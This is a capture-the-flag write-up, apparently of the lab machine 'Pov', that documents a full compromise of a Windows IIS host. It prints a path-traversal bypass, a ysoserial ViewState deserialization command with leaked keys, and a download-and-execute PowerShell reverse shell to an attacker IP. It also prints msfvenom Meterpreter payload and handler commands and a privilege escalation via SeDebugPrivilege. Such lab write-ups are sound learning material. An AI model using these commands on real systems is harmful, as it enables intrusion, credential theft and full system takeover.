---
publish: true
title: Pov
created: 2026-12-07T00:56:08.160Z
modified: 2026-12-31T05:16:02.802Z
---

![](<attachments/Pasted image 20261231001447.png>)

Initial Nmap Scan:
```
sudo nmap -sC -sV -Pn -oA nmap_scan 10.129.230.183
```

Nmap result:
```
80/tcp open  http    Microsoft IIS httpd 10.0  
|_http-title: pov.htb  
| http-methods:    
|_  Potentially risky methods: TRACE  
|_http-server-header: Microsoft-IIS/10.0  
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

We come across the webpage. We can automatically note the potential domain set as the tab title:
![1311](<attachments/Pasted image 20261206200154.png>)

I added this to our hosts file for the future. 

After further inspection of the site, I discovered the following message in the html:
![](<attachments/Pasted image 20261206201357.png>)

Giving us another subdomain "dev.pov.htb" to add to our hosts file.

Visiting the webpage, we come across a personal portfolio site. 
![1352](<attachments/Pasted image 20261206203200.png>)

Which I also notice has this "Download CV" option as well:
![896](<attachments/Pasted image 20261206203235.png>)

Further analyzing the POST request we make to get it, we see the "file" POST parameter dictates what file we are going to get.

![803](<attachments/Pasted image 20261206203319.png>)

After playing around with the parameter, it at least seems we can access other files on the server through here, but not exactly an LFI just yet:
![1305](<attachments/Pasted image 20261206221131.png>)

Attempting to try the same thing by "going back" a directory, it looks like there is a potential filter for the directory traversal. We can tell we are hitting exact same file due to the identical file size:
![1309](<attachments/Pasted image 20261206221249.png>)

After attempting various path traversal methods, we discover it was simply filtering "../"

We bypassed this filter by doubling the characters "....//" 

![1223](<attachments/Pasted image 20261206221551.png>)

This information will allow us to abuse ysoserial against the server. The webconfig file has the decryption and validation key. (https://github.com/pwntester/ysoserial.net/tree/master/ysoserial)

Using this tool, we build a malicious payload to insert to the ViewState Parameter, using the command with the web.config values:

```
.\ysoserial.exe -p ViewState -g TextFormattingRunProperties --path="/portfolio" --apppath="/" --decryptionalg="AES" --decryptionkey="74477CEBDD09D66A4D4A8C8B5082A4CF9A15BE54A94F6F80D5E822F347183B43" --validationalg="SHA1" --validationkey="5620D3D029F914F4CDF25869D24EC2DA517435B200CCF1ACFA1EDE22213BECEB55BA3CF576813C3301FCB07018E605E7B7872EEACE791AAD71A267BC16633468" -c "ping 10.10.14.224"
```

![](<attachments/Pasted image 20261206235502.png>)

I setup a TCP listener to validate our test (Which is a simple ping command)

```
sudo tcpdump -n -i tun0 icmp
```

Inserted the payload to send to the server:
![1150](<attachments/Pasted image 20261206235729.png>)

The test proves to be successful:

![](<attachments/Pasted image 20261206235749.png>)

Now we will regenerate the payload to be a reverse shell.

![](<attachments/Pasted image 20261207000456.png>)

We received a session!

These sessions seem to be very unstable, however, I managed to list the Documents directory after many restarted sessions. I came across an interesting file: connection.xml 
![](<attachments/Pasted image 20261207204248.png>)

It appears the PSCredential is exposable under our sfitz user context. This allows us to get the user for the alaading account

![](<attachments/Pasted image 20261207204636.png>)

We can use these credentials to run commands as this user within the same reverse shell session. 

```powershell
$username = "alaading"  
$password = "f8gQ8<snip>" | ConvertTo-SecureString -AsPlainText -Force  
$cred = New-Object System.Management.Automation.PSCredential($username, $password)  
PS C:\windows\system32\inetsrv> Invoke-Command -ComputerName localhost -Credential $cred -ScriptBlock { whoami }
```

Since this command was successful, we can easily execute a reverse shell instead under the alaading user's context. This immediately gets us our first flag:
![](<attachments/Pasted image 20261207210319.png>)

I immediately run the typical initial access checklist of commands to discover a dangerous user privilege:

![](<attachments/Pasted image 20261207210410.png>)

We need a way to Enable the privilege. It appears that we are unable to do so since our reverse shell was generated using "Invoke-Command". Instead, going back to our previous point of compromise, we will use *RunasCs.exe* to execute commands as our target user, alongside a nishang shell script. 

We use the same method as earlier with the python http server to transfer RunasCs.exe over. This binary can be found here: https://github.com/antonioCoco/RunasCs/releases

We also plan to use the following shell script: https://github.com/samratashok/nishang/blob/master/Shells/Invoke-PowerShellTcp.ps1

Setting up a listener on my attack box:
```
rlwrap nc -lvnp 7009
```

Executing the reverse shell script under our initial user's context (sfitz)
```
.\RunasCs.exe alaading f8gQ8<snip> "powershell iex (New-Object Net.WebClient).DownloadString('http://10.10.14.224:81/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.224 -Port 7009 "
```

After a successful connection, we can see that we have the SeDebugPrivilege enabled. 

![](<attachments/Pasted image 20261208011830.png>)

There are a couple ways we can go about this, however, I will choose to use a Meterpreter shell in order to migrate our process into one that is using SYSTEM privileges. In my experience with this box, the instability of the shell (Using Invoke-Command) wouldn't let this follow through, which is why we are doing this after already getting another shell. 

generate our reverse TCP payload:
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=tun0 LPORT=7010 -f exe -o 1234.exe
```

we setup our listener:
```
msfconsole -q  
use exploit/multi/handler  
set payload windows/x64/meterpreter/reverse_tcp  
set LHOST tun0  
set LPORT 7010 
run
```

Like earlier, we download it from the client's end pulling from our python http server. After running the program, we receive a successful shell. 

This process looked nice to migrate into:
![](<attachments/Pasted image 20261208203006.png>)

```
migrate 2320
```

![](<attachments/Pasted image 20261208203051.png>)

It is important to note that we can abuse this migration tactic because of the SeDebugPrivilege. This allowed us to inject ourselves into a process already running as system, giving us a system shell.

Dropping into our session with the shell command, we see we have system privileges:
![](<attachments/Pasted image 20261208203136.png>)

This gets us our final flag!
![](<attachments/Pasted image 20261208203226.png>)